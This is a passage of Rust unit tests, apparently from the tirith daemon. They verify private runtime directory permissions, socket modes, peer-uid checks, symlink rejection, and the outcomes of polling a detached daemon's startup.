        super::ensure_private_dir(&nested).expect("create private dir");
        assert!(nested.is_dir());
        assert_eq!(mode_of(&nested), 0o700, "leaf dir must be 0700");
        // The intermediate dir we created is locked down too.
        assert_eq!(
            mode_of(&tmp.path.join("a")),
            0o700,
            "parent dir must be 0700"
        );
    }

    /// A pre-existing, looser-permission dir is tightened back to 0700 (closes a
    /// peer pre-creating the path world-writable before the daemon starts).
    #[cfg(unix)]
    #[test]
    fn ensure_private_dir_tightens_existing_loose_dir() {
        use std::os::unix::fs::PermissionsExt;
        let tmp = TmpDir::new("tighten");
        std::fs::create_dir_all(&tmp.path).expect("pre-create");
        std::fs::set_permissions(&tmp.path, std::fs::Permissions::from_mode(0o777))
            .expect("loosen");
        assert_eq!(mode_of(&tmp.path), 0o777, "precondition: world-writable");
        super::ensure_private_dir(&tmp.path).expect("tighten");
        assert_eq!(mode_of(&tmp.path), 0o700, "must be re-tightened to 0700");
    }

    /// After binding a real listener, `set_socket_perms` leaves the socket file
    /// at mode 0600 (mirrors `run_server`'s post-bind step).
    #[cfg(unix)]
    #[test]
    fn set_socket_perms_makes_socket_0600() {
        let tmp = TmpDir::new("sock");
        super::ensure_private_dir(&tmp.path).expect("dir");
        let sock = tmp.path.join("daemon.sock");
        let _listener = std::os::unix::net::UnixListener::bind(&sock).expect("bind");
        super::set_socket_perms(&sock).expect("chmod socket");
        assert_eq!(mode_of(&sock), 0o600, "socket must be owner-only 0600");
        // And the containing runtime dir is 0700.
        assert_eq!(mode_of(&tmp.path), 0o700, "runtime dir must be 0700");
    }

    /// `peer_euid` on a self-connected socket pair reports our own euid, and the
    /// daemon's accept-time comparison (`uid == geteuid()`) accepts it. A forged
    /// non-matching uid is rejected by the same comparison.
    #[cfg(unix)]
    #[test]
    fn peer_euid_matches_self_and_rejects_other() {
        use std::os::unix::io::AsRawFd;
        let (a, _b) = std::os::unix::net::UnixStream::pair().expect("socketpair");
        let me = unsafe { libc::geteuid() };

        let peer = super::peer_euid(a.as_raw_fd());
        // Here we expect a concrete answer equal to our own euid.
        #[cfg(any(target_os = "linux", target_os = "android", target_os = "macos"))]
        {
            let peer = peer.expect("peer_euid should resolve here");
            assert_eq!(peer, me, "a self-connected pair must report our euid");
        }

        // The accept-loop decision: accept iff Some(uid) == me. A mismatching
        // uid (here me+1) must be rejected regardless of platform.
        let accepts = |p: Option<u32>| matches!(p, Some(uid) if uid == me);
        if peer.is_some() {
            assert!(accepts(peer), "matching euid must be accepted");
        }
        assert!(
            !accepts(Some(me.wrapping_add(1))),
            "a non-matching euid must be rejected"
        );
        assert!(
            !accepts(None),
            "missing peer creds must be rejected (fail closed)"
        );
    }

    /// The client asks the same question about the daemon, right after it connects.
    #[cfg(any(target_os = "linux", target_os = "macos"))]
    #[test]
    fn the_client_knows_its_own_daemon_before_it_answers() {
        let tmp = TmpDir::new("own-daemon");
        super::ensure_private_dir(&tmp.path).expect("dir");
        let sock = tmp.path.join("daemon.sock");
        let _listener = std::os::unix::net::UnixListener::bind(&sock).expect("bind");
        let stream = std::os::unix::net::UnixStream::connect(&sock).expect("connect");
        assert!(super::is_own_daemon(&stream));
    }

    /// The runtime dir is the state dir when available, and `socket_path` /
    /// `pid_path` sit directly inside it (no bare-`/tmp` join).
    #[cfg(unix)]
    #[test]
    fn runtime_dir_drives_socket_and_pid_paths() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = super::runtime_dir();
        if let Some(state) = tirith_core::policy::state_dir() {
            assert_eq!(dir, state, "runtime dir should prefer state_dir when set");
        }
        assert_eq!(super::socket_path(), dir.join("daemon.sock"));
        assert_eq!(super::pid_path(), dir.join("daemon.pid"));
        // Whatever the runtime dir is, it is never the shared, world-writable
        // tempdir itself (F19): a fallback must be a uid-scoped *subdir*.
        assert_ne!(
            dir,
            std::env::temp_dir(),
            "runtime dir must never be the bare tempdir"
        );
    }

    /// The `/tmp` fallback (used only when `state_dir()` is `None`) is a
    /// uid-scoped `tirith-<uid>` subdirectory of the tempdir, not bare `/tmp`.
    /// Verified by replicating the fallback construction so the test never has to
    /// mutate process-global `HOME` / `XDG_STATE_HOME` (which would race other
    /// parallel tests in this binary).
    #[cfg(unix)]
    #[test]
    fn tmp_fallback_dir_is_uid_scoped() {
        let uid = unsafe { libc::geteuid() };
        let fallback = std::env::temp_dir().join(format!("tirith-{uid}"));
        let tmp = std::env::temp_dir();
        assert!(
            fallback.starts_with(&tmp) && fallback != tmp,
            "fallback must be a subdir of the tempdir, got {}",
            fallback.display()
        );
        let name = fallback.file_name().and_then(|s| s.to_str()).unwrap_or("");
        assert_eq!(name, format!("tirith-{uid}"), "fallback must be uid-scoped");
        // `ensure_private_dir` (the helper run_server uses on this path)
        // materializes any such dir at 0700 — proven by
        // `ensure_private_dir_creates_0700`, so we don't touch the shared
        // production fallback path here.
    }

    /// A pre-existing fallback dir owned by us at exactly mode 0700 is accepted
    /// (the common case: our own prior run, or a freshly created dir).
    #[cfg(unix)]
    #[test]
    fn ensure_private_dir_accepts_owned_0700() {
        use std::os::unix::fs::PermissionsExt;
        let tmp = TmpDir::new("accept0700");
        std::fs::create_dir_all(&tmp.path).expect("pre-create");
        std::fs::set_permissions(&tmp.path, std::fs::Permissions::from_mode(0o700)).expect("0700");
        // Owned by us (this process created it) and exactly 0700 → accepted.
        super::ensure_private_dir(&tmp.path).expect("owned 0700 dir must be accepted");
        assert_eq!(mode_of(&tmp.path), 0o700, "still 0700 after the gate");
    }

    /// A fallback dir with loose perms (0777) that WE own is tightened to 0700 and
    /// then accepted — the gate coerces our own loosened dir but never an
    /// attacker-owned one (that path fails the ownership check, which we can't
    /// simulate without root).
    #[cfg(unix)]
    #[test]
    fn ensure_private_dir_tightens_loose_owned_dir() {
        use std::os::unix::fs::PermissionsExt;
        let tmp = TmpDir::new("loose0777");
        std::fs::create_dir_all(&tmp.path).expect("pre-create");
        std::fs::set_permissions(&tmp.path, std::fs::Permissions::from_mode(0o777))
            .expect("loosen");
        assert_eq!(mode_of(&tmp.path), 0o777, "precondition: world-writable");
        // We own it, so the gate tightens 0777 → 0700 and the re-stat passes.
        super::ensure_private_dir(&tmp.path)
            .expect("owned loose dir must be tightened, not rejected");
        assert_eq!(mode_of(&tmp.path), 0o700, "must be re-tightened to 0700");
    }

    /// A runtime dir that is a SYMLINK (even to a directory we own) is rejected:
    /// `ensure_private_dir` lstat-refuses it rather than binding through the link.
    /// This exercises the same fail-closed gate that rejects an attacker-owned
    /// pre-created `/tmp/tirith-<uid>` (which we cannot simulate without root).
    #[cfg(unix)]
    #[test]
    fn ensure_private_dir_rejects_symlinked_dir() {
        use std::os::unix::fs::PermissionsExt;
        let tmp = TmpDir::new("symlink");
        // A real target dir we own, locked down to 0700 so ONLY the symlink-ness
        // (not perms/ownership) is what the gate rejects.
        let target = tmp.path.join("real-target");
        std::fs::create_dir_all(&target).expect("create target");
        std::fs::set_permissions(&target, std::fs::Permissions::from_mode(0o700)).expect("0700");

        let link = tmp.path.join("link-to-target");
        std::os::unix::fs::symlink(&target, &link).expect("create symlink");

        let err = super::ensure_private_dir(&link)
            .expect_err("a symlinked runtime dir must be rejected (fail closed)");
        let msg = err.to_string();
        assert!(
            msg.contains("symlink") || msg.contains("not a directory"),
            "rejection must cite the symlink, got: {msg}"
        );
        // The target's mode was NOT coerced through the link.
        assert_eq!(
            mode_of(&target),
            0o700,
            "gate must not chmod through the link"
        );
    }

    /// `dir_owned_by_euid` is true for a real dir we own and false for a symlink
    /// (even one pointing at a dir we own) — the predicate that decides whether
    /// `/run/user/<euid>` is a usable runtime base.
    #[cfg(unix)]
    #[test]
    fn dir_owned_by_euid_rejects_symlink() {
        let tmp = TmpDir::new("ownedby");
        let euid = unsafe { libc::geteuid() };
        let target = tmp.path.join("d");
        std::fs::create_dir_all(&target).expect("create dir");
        assert!(
            super::dir_owned_by_euid(&target, euid),
            "a real dir we own must be accepted"
        );

        let link = tmp.path.join("link");
        std::os::unix::fs::symlink(&target, &link).expect("symlink");
        assert!(
            !super::dir_owned_by_euid(&link, euid),
            "a symlink must be rejected even when its target is owned by us"
        );

        // A non-existent path is not a usable base.
        assert!(
            !super::dir_owned_by_euid(&tmp.path.join("missing"), euid),
            "a missing path must be rejected"
        );
    }

    #[cfg(unix)]
    #[test]
    fn dir_owned_by_euid_rejects_group_or_other_writable() {
        use std::os::unix::fs::PermissionsExt;
        let tmp = TmpDir::new("loosebase");
        let euid = unsafe { libc::geteuid() };
        let dir = tmp.path.join("d");
        std::fs::create_dir_all(&dir).expect("create dir");
        // A base we own but that is group/other-writable lets another user swap the
        // leaf dir or socket from the parent, so it must be rejected.
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o777)).expect("chmod");
        assert!(
            !super::dir_owned_by_euid(&dir, euid),
            "a group/other-writable base must be rejected even when we own it"
        );
        // Tightening to 0700 makes it acceptable again.
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o700)).expect("chmod");
        assert!(
            super::dir_owned_by_euid(&dir, euid),
            "an owned 0700 base must be accepted"
        );
    }

    /// `runtime_dir()` honors `XDG_RUNTIME_DIR` (as `<dir>/tirith`) when
    /// `state_dir()` is unset. The shared guard serializes the environment
    /// override and restores whether every input was originally set or unset.
    #[cfg(unix)]
    #[test]
    fn runtime_dir_prefers_xdg_runtime_dir_when_no_state_dir() {
        let mut tmp = TmpDir::new("xdgrt");
        std::fs::create_dir_all(&tmp.path).expect("create");
        tmp.global.set_env("XDG_RUNTIME_DIR", &tmp.path);
        // Inject the unavailable higher-priority state-dir result directly.
        // On macOS `home::home_dir()` can resolve the account home even after
        // HOME is removed, so environment removal does not prove this branch.
        let dir = super::runtime_dir_with_state(None);
        assert_eq!(
            dir,
            tmp.path.join("tirith"),
            "with no state_dir, XDG_RUNTIME_DIR/tirith should win"
        );
    }

    // ---- D: `daemon start --detach` startup verification (FIX S1) ----

    /// Spawn a real, long-lived child so `poll_startup` can observe it as alive.
    /// Killed on drop so a passing/failing test never leaks a process.
    #[cfg(unix)]
    struct LiveChild(std::process::Child);

    #[cfg(unix)]
    impl LiveChild {
        /// A process that stays alive well past the poll budget.
        fn sleeping() -> Self {
            let child = std::process::Command::new("sleep")
                .arg("30")
                .stdin(std::process::Stdio::null())
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null())
                .spawn()
                .expect("spawn `sleep 30`");
            Self(child)
        }
    }

    #[cfg(unix)]
    impl Drop for LiveChild {
        fn drop(&mut self) {
            let _ = self.0.kill();
            let _ = self.0.wait();
        }
    }

    /// When the socket appears while the child is still alive, `poll_startup`
    /// reports `SocketUp` — the success path of FIX S1.
    #[cfg(unix)]
    #[test]
    fn poll_startup_reports_socket_up_when_socket_appears() {
        let tmp = TmpDir::new("poll-up");
        std::fs::create_dir_all(&tmp.path).expect("dir");
        let sock = tmp.path.join("daemon.sock");
        // Create the "socket" file up front; the live child never touches it, so
        // this isolates the socket-appeared decision from any real daemon.
        std::fs::write(&sock, b"").expect("create sock placeholder");

        let mut live = LiveChild::sleeping();
        let outcome =
            super::poll_startup(&mut live.0, &sock, 20, std::time::Duration::from_millis(5));
        assert!(
            matches!(outcome, super::StartupOutcome::SocketUp),
            "socket present + child alive must yield SocketUp, got {outcome:?}"
        );
    }

    /// When the child exits before the socket appears, `poll_startup` reports
    /// `ChildExited` (carrying the status) instead of blindly succeeding — the
    /// core of FIX S1.
    #[cfg(unix)]
    #[test]
    fn poll_startup_reports_child_exited_when_child_dies() {
        let tmp = TmpDir::new("poll-exit");
        std::fs::create_dir_all(&tmp.path).expect("dir");
        // No socket is ever created.
        let sock = tmp.path.join("daemon.sock");

        // `true` exits 0 immediately; wait for it so the first `try_wait()` in
        // `poll_startup` observes the exit deterministically.
        let mut child = std::process::Command::new("true")
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("spawn `true`");
        let _ = child.wait();

        let outcome =
            super::poll_startup(&mut child, &sock, 20, std::time::Duration::from_millis(5));
        match outcome {
            super::StartupOutcome::ChildExited(status) => {
                assert!(status.success(), "`true` exits 0");
            }
            other => panic!("an early-exiting child must yield ChildExited, got {other:?}"),
        }
        assert!(!sock.exists(), "no socket should have been created");
    }

    /// When the child stays alive but the socket never appears, `poll_startup`
    /// reports `TimedOut` after exhausting its attempt budget.
    #[cfg(unix)]
    #[test]
    fn poll_startup_times_out_when_no_socket() {
        let tmp = TmpDir::new("poll-timeout");
        std::fs::create_dir_all(&tmp.path).expect("dir");
        let sock = tmp.path.join("daemon.sock"); // never created

        let mut live = LiveChild::sleeping();
        let outcome = super::poll_startup(
            &mut live.0,
            &sock,
            3, // tiny budget so the test is fast
            std::time::Duration::from_millis(5),
        );
        assert!(
            matches!(outcome, super::StartupOutcome::TimedOut),
            "alive child + no socket must time out, got {outcome:?}"
        );
    }

    /// End-to-end: `start(true)` spawns a detached daemon, the socket appears,
    /// the daemon is reachable (`status()` pings it successfully), then `stop()`
    /// tears it down.
    ///
    /// `#[ignore]` because it spawns a real detached daemon and binds a socket;
    /// the shared guard still isolates and exactly restores its process state.
    #[cfg(unix)]
    #[test]
    #[ignore = "spawns a detached daemon and binds a real socket"]
    fn start_detach_spawns_verifies_and_stops() {
        let mut tmp = TmpDir::new("detach-e2e");
        std::fs::create_dir_all(&tmp.path).expect("create state dir");
        tmp.global.set_env("XDG_STATE_HOME", &tmp.path);

        // Ensure a clean slate (no leftover pid/sock from a prior run).
        let _ = super::stop();

        let code = super::start(true);
        assert_eq!(code, 0, "start(true) must verify startup and return 0");

        // The detached child's foreground `run_server` bound the socket and wrote
        // the PID file; `status()` connects + pings to confirm reachability.
        assert!(
            super::socket_path().exists(),
            "socket must exist after start"
        );
        assert_eq!(super::status(), 0, "daemon must be reachable via ping");

        assert_eq!(super::stop(), 0, "stop() must shut the daemon down");
    }

    /// The detach path honors the pre-spawn already-running guard: once a daemon
    /// is up, a second `start(true)` must short-circuit with `1` (mirroring the
    /// foreground path) instead of mistaking the live socket for a freshly bound
    /// child and reporting `0`.
    ///
    /// `#[ignore]` for the same reason as the end-to-end test above: it spawns
    /// a real detached daemon and binds a socket.
    #[cfg(unix)]
    #[test]
    #[ignore = "spawns a detached daemon and binds a real socket"]
    fn start_detach_short_circuits_when_already_running() {
        let mut tmp = TmpDir::new("detach-already-running");
        std::fs::create_dir_all(&tmp.path).expect("create state dir");
        tmp.global.set_env("XDG_STATE_HOME", &tmp.path);

        // Clean slate, then bring a daemon up so the socket + PID file exist.
        let _ = super::stop();
        assert_eq!(super::start(true), 0, "first start(true) must succeed");

        // Second detach attempt must hit the already-running guard and return 1,
        // NOT report a spurious "started in background" for a throwaway child.
        assert_eq!(
            super::start(true),
            1,
            "a second start(true) must short-circuit as already-running"
        );

        assert_eq!(super::stop(), 0, "stop() must shut the daemon down");
    }
}
